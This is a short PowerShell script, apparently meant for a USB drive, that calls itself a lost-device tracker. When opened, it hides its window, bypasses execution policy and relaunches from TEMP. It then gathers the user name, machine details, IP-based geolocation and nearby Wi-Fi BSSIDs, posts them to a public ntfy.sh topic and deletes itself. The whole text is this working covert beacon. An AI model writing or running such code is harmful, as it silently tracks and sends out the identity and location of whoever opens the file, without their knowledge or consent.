# If we were launched directly from the Run box, re-launch ourselves
# hidden from TEMP and exit instantly (closes the console immediately)
if ($MyInvocation.MyCommand.Path -notlike "*$env:TEMP*") {
  $dst = Join-Path $env:TEMP ("w" + (Get-Random) + ".ps1")
  Copy-Item $MyInvocation.MyCommand.Path $dst -Force
  Start-Process powershell -WindowStyle Hidden -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File',$dst
  Start-Sleep 1
  exit
}

# ---- payload (runs hidden) ----
$geo  = try { Invoke-RestMethod https://ipinfo.io/json -TimeoutSec 8 } catch {}
$wifi = ((netsh wlan show networks mode=bssid) -join "`n")
$cs   = Get-CimInstance Win32_ComputerSystem

$msg = @"
LOST DEVICE REPORT
HOST : $env:COMPUTERNAME
USER : $env:USERDOMAIN\$env:USERNAME
MODEL: $($cs.Manufacturer) $($cs.Model)
IP   : $($geo.ip) | $($geo.city), $($geo.region), $($geo.country) | $($geo.org)
LOC  : $($geo.loc)
NETWORKS:
$wifi
"@

Invoke-RestMethod "https://ntfy.sh/Lost_usb_windows" `
  -Method Post -ContentType "text/plain" `
  -Headers @{ Title = "Lost device found (Windows)" } -Body $msg

# self-delete after a delay
Start-Sleep 15
Remove-Item $MyInvocation.MyCommand.Path -Force -ErrorAction SilentlyContinue  